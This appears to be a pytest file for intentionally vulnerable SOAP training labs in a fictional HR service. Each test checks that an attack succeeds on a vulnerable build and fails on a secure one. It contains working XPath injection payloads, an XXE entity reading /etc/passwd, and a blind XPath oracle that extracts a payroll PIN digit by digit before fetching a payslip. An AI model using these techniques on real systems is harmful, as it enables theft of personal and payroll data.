"""The HRDirectory SOAP labs of the people service (PLAN §13): SOAP-01 FindEmployees, SOAP-04 the legacy
VerifyEmployee action and GetPayslip, SOAP-08 the SOAP 1.2 binding of UpdateDirectoryProfile and GetMyTeam.

Each exploit works on the vulnerable build and is blocked on the secure build, while the documented use works in
both. The envelope handling (hardened parser, versions, faults) is the same in both builds."""
from __future__ import annotations

from lxml import etree

from conftest import HR, JORDAN, NINA, SEEDS, SOAP_NS, envelope, hr_call, xml_text

LEGACY_ACTION = "http://hr.nexacorp.example/2019/VerifyEmployee"
LEGACY_NS = "http://hr.nexacorp.example/2019/"
PIN = SEEDS["soap-hr-legacy-soapaction"]["payroll_pin"]
DIGITS = "0123456789"


def parse(reply: dict) -> etree._Element:
    assert reply["ok"] is True, reply
    return etree.fromstring(reply["result"]["body"].encode("utf-8"))


def texts(root: etree._Element, name: str) -> list[str]:
    return [n.text or "" for n in root.iter(f"{{{HR}}}{name}", f"{{{LEGACY_NS}}}{name}")]


def ids(root: etree._Element, item: str) -> list[str]:
    return [n.get("id") for n in root.iter(f"{{{HR}}}{item}")]


def fault_text(reply: dict) -> str:
    root = parse(reply)
    return " ".join(t for t in root.itertext())


def status(reply: dict) -> int:
    return reply["result"]["status"]


# ------------------------------------------------------------------------------ envelopes and faults
def test_response_envelopes_follow_the_request_version(svc, mode):
    svc.prepare("soap-hr-find-employees", mode)
    for version, content_type in (("1.1", "text/xml; charset=utf-8"),
                                  ("1.2", "application/soap+xml; charset=utf-8")):
        reply = svc.op("soap.hr_find_employees", JORDAN,
                       **hr_call("FindEmployees", {"departmentCode": "FIN", "nameContains": ""}, version))
        root = parse(reply)
        assert reply["result"]["content_type"] == content_type and status(reply) == 200
        assert root.tag == f"{{{SOAP_NS[version]}}}Envelope"
        body = root.find(f"{{{SOAP_NS[version]}}}Body")
        assert body[0].tag == f"{{{HR}}}FindEmployeesResponse"
        assert "Priya Natarajan" in texts(root, "name")


def test_doctype_is_refused_with_a_client_fault_in_both_modes(svc, mode):
    svc.prepare("soap-hr-find-employees", mode)
    for version, code, http in (("1.1", "soap:Client", 500), ("1.2", "soap:Sender", 400)):
        params = hr_call("FindEmployees", {"departmentCode": "FIN", "nameContains": "&x;"}, version)
        params["envelope"] = ('<?xml version="1.0"?><!DOCTYPE soap:Envelope [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
                              + params["envelope"].split("?>", 1)[1])
        reply = svc.op("soap.hr_find_employees", JORDAN, **params)
        assert status(reply) == http and code in fault_text(reply)
        assert "could not be parsed" in fault_text(reply) and "root:" not in reply["result"]["body"]
        assert reply["meta"]["selected"] == [] and reply["meta"]["error_kind"] == "bad_request"


def test_version_mismatch_and_wrong_operation(svc):
    svc.prepare("soap-hr-find-employees", "vulnerable")
    params = hr_call("FindEmployees", {"departmentCode": "FIN", "nameContains": ""}, "1.2")
    params["soap_version"] = "1.1"                                     # a 1.2 envelope sent as text/xml
    reply = svc.op("soap.hr_find_employees", JORDAN, **params)
    assert status(reply) == 500 and "soap:VersionMismatch" in fault_text(reply)
    reply = svc.op("soap.hr_find_employees", JORDAN, **hr_call("GetMyTeam", {}, action=f"{HR}#FindEmployees"))
    assert status(reply) == 500 and "does not contain a FindEmployees request" in fault_text(reply)
    reply = svc.op("soap.hr_find_employees", JORDAN, envelope=envelope(""), soap_version="1.1",
                   action=f"{HR}#FindEmployees")
    assert "Body is empty" in fault_text(reply)
    reply = svc.op("soap.hr_find_employees", JORDAN, envelope="<not-soap/>", soap_version="1.1",
                   action=f"{HR}#FindEmployees")
    assert "not a SOAP envelope" in fault_text(reply)


# ------------------------------------------------------------------------------ SOAP-01 FindEmployees
FIND_PAYLOAD = "zz') or @id='E0868' or contains(name/display,'zz"


def test_find_employees_parity(svc, mode):
    svc.prepare("soap-hr-find-employees", mode)
    root = parse(svc.op("soap.hr_find_employees", JORDAN,
                        **hr_call("FindEmployees", {"departmentCode": "ENG", "nameContains": "a"})))
    found = ids(root, "employee")
    assert found and "E0868" not in found and texts(root, "count") == [str(len(found))]


def test_find_employees_exploit_vulnerable(svc):
    svc.prepare("soap-hr-find-employees", "vulnerable")
    reply = svc.op("soap.hr_find_employees", JORDAN,
                   **hr_call("FindEmployees", {"departmentCode": "ENG", "nameContains": FIND_PAYLOAD}))
    assert reply["meta"]["selected"] == ["E0868"] and "Samuel Adeyemi" in texts(parse(reply), "name")


def test_find_employees_exploit_secure(svc):
    svc.prepare("soap-hr-find-employees", "secure")
    reply = svc.op("soap.hr_find_employees", JORDAN,
                   **hr_call("FindEmployees", {"departmentCode": "ENG", "nameContains": FIND_PAYLOAD}))
    assert reply["meta"]["selected"] == [] and "Samuel Adeyemi" not in reply["result"]["body"]
    assert "$n" in reply["meta"]["expression"]
    dept = svc.op("soap.hr_find_employees", JORDAN, **hr_call(
        "FindEmployees", {"departmentCode": "ENG' or @id='E0868' or 'a'='b", "nameContains": ""}))
    assert status(dept) == 500 and "not a known department code" in fault_text(dept)


# ------------------------------------------------------------------------------ SOAP-04 legacy SOAPAction
def verify(svc, employee_id: str, dob: str, legacy: bool = False) -> dict:
    if legacy:
        body = (f'<v1:VerifyEmployee xmlns:v1="{LEGACY_NS}"><v1:employeeId>{employee_id}</v1:employeeId>'
                f"<v1:dateOfBirth>{xml_text(dob)}</v1:dateOfBirth></v1:VerifyEmployee>")
        return svc.op("soap.hr_verify_employee", JORDAN, envelope=envelope(body), soap_version="1.1",
                      action=LEGACY_ACTION)
    return svc.op("soap.hr_verify_employee", JORDAN,
                  **hr_call("VerifyEmployee", {"employeeId": employee_id, "dateOfBirth": dob}))


def verified(reply: dict) -> bool | None:
    if status(reply) != 200:
        return None
    return texts(parse(reply), "verified") == ["true"]


def test_verify_parity_on_both_actions(svc, mode):
    svc.prepare("soap-hr-legacy-soapaction", mode)
    for legacy in (False, True):
        assert verified(verify(svc, "E1104", "1992-04-17", legacy)) is True
        assert verified(verify(svc, "E1104", "1992-04-18", legacy)) is False
    # the current action validates in both builds
    reply = verify(svc, "E1104", "x' or 'a'='a")
    assert status(reply) == 500 and "YYYY-MM-DD" in fault_text(reply)


def oracle(svc, condition: str) -> bool:
    return verified(verify(svc, "E1004", f"x' or ({condition}) and 'a'='a", legacy=True)) is True


def test_legacy_action_is_a_blind_oracle_that_reads_the_payroll_pin(svc):
    svc.prepare("soap-hr-legacy-soapaction", "vulnerable")
    assert oracle(svc, "'a'='a'") and not oracle(svc, "'a'='b'")
    value = "/directory/employee[@id='E1004']/payroll/@pin"
    pin = ""
    for n in range(1, 9):
        lo, hi = 0, len(DIGITS)
        while hi - lo > 1:
            mid = (lo + hi) // 2
            if oracle(svc, f"string-length(substring-before('{DIGITS}', substring({value},{n},1))) < {mid}"):
                hi = mid
            else:
                lo = mid
        pin += DIGITS[lo]
    assert pin == PIN
    reply = svc.op("soap.hr_get_payslip", JORDAN, **hr_call(
        "GetPayslip", {"employeeId": "E1004", "period": "2026-11", "payrollPin": pin}))
    assert reply["meta"]["event"] == {"type": "document.released", "object": "PS-E1004-2026-11"}
    root = parse(reply)
    assert texts(root, "employeeName") == ["Daniel Whitcombe"] and texts(root, "net")[0]


def test_legacy_action_is_validated_in_the_secure_build(svc):
    svc.prepare("soap-hr-legacy-soapaction", "secure")
    assert not oracle(svc, "'a'='a'")
    reply = verify(svc, "E1004", "x' or ('a'='a') and 'a'='a", legacy=True)
    assert status(reply) == 500 and "YYYY-MM-DD" in fault_text(reply)
    assert verified(verify(svc, "E1104", "1992-04-17", legacy=True)) is True
    assert "$dob" in svc.op("soap.hr_verify_employee", JORDAN, **hr_call(
        "VerifyEmployee", {"employeeId": "E1104", "dateOfBirth": "1992-04-17"}))["meta"]["expression"]


def test_payslip_rules(svc, mode):
    svc.prepare("soap-hr-legacy-soapaction", mode)
    wrong = svc.op("soap.hr_get_payslip", JORDAN, **hr_call(
        "GetPayslip", {"employeeId": "E1004", "period": "2026-11", "payrollPin": "00000000"}))
    assert status(wrong) == 500 and "not valid" in fault_text(wrong) and wrong["meta"]["event"] is None
    assert wrong["meta"]["error_kind"] == "invalid_code"
    for _ in range(9):
        svc.op("soap.hr_get_payslip", JORDAN, **hr_call(
            "GetPayslip", {"employeeId": "E1004", "period": "2026-11", "payrollPin": "00000000"}))
    limited = svc.op("soap.hr_get_payslip", JORDAN, **hr_call(
        "GetPayslip", {"employeeId": "E1004", "period": "2026-11", "payrollPin": PIN}))
    assert "Too many attempts" in fault_text(limited) and limited["meta"]["event"] is None


# ------------------------------------------------------------------------------ SOAP-08 SOAP 1.2 binding
TEAM_PAYLOAD = "zz') or @id='E0870' or contains(title,'zz"


def update(svc, value: str, version: str, actor=JORDAN) -> dict:
    return svc.op("soap.hr_update_profile", actor, **hr_call("UpdateDirectoryProfile", {"teamFilter": value},
                                                             version))


def my_team(svc, version: str = "1.1", actor=JORDAN) -> dict:
    return svc.op("soap.hr_get_my_team", actor, **hr_call("GetMyTeam", {}, version))


def test_team_profile_parity(svc, mode):
    svc.prepare("soap-hr-profile-soap12", mode)
    for version in ("1.1", "1.2"):
        assert texts(parse(update(svc, "Analyst", version)), "saved") == ["true"]
        root = parse(my_team(svc, version))
        members = ids(root, "member")
        assert members and "E0870" not in members and "E1104" in members
        assert all("Analyst" in t for t in texts(root, "title"))
    assert texts(parse(my_team(svc, actor=NINA)), "teamFilter") == ["Analyst"]          # seeded preference


def test_soap11_binding_validates_in_both_modes(svc, mode):
    svc.prepare("soap-hr-profile-soap12", mode)
    reply = update(svc, TEAM_PAYLOAD, "1.1")
    assert status(reply) == 500 and "letters and spaces" in fault_text(reply)


def test_soap12_binding_stores_a_payload_that_my_team_runs(svc):
    svc.prepare("soap-hr-profile-soap12", "vulnerable")
    stored = update(svc, TEAM_PAYLOAD, "1.2")
    assert status(stored) == 200 and stored["meta"]["selected"] == []          # nothing happens when stored
    reply = my_team(svc)
    assert "E0870" in reply["meta"]["selected"] and "Diego Ramirez" in texts(parse(reply), "name")


def test_soap12_binding_is_validated_and_the_read_is_bound_in_the_secure_build(svc):
    svc.prepare("soap-hr-profile-soap12", "secure")
    reply = update(svc, TEAM_PAYLOAD, "1.2")
    assert status(reply) == 400 and "soap:Sender" in fault_text(reply)
    # a payload already stored (written before the fix) is still bound when it is read
    lab = svc.app.config["STORE"].labs["soap-hr-profile-soap12"]
    profile = etree.SubElement(lab.root.find("profiles"), "profile", owner="U1104")
    etree.SubElement(profile, "team-filter").text = TEAM_PAYLOAD
    reply = my_team(svc)
    assert reply["meta"]["selected"] == [] and "$filter" in reply["meta"]["expression"]


def test_team_profile_snapshot_survives_a_restart(make_service, state_dir):
    svc = make_service()
    svc.reset("soap-hr-profile-soap12")
    update(svc, "Manager", "1.1")
    assert (state_dir / "soap-hr-profile-soap12.xml").exists()
    again = make_service()
    assert texts(parse(my_team(again)), "teamFilter") == ["Manager"]
    again.reset("soap-hr-profile-soap12")
    assert not (state_dir / "soap-hr-profile-soap12.xml").exists()
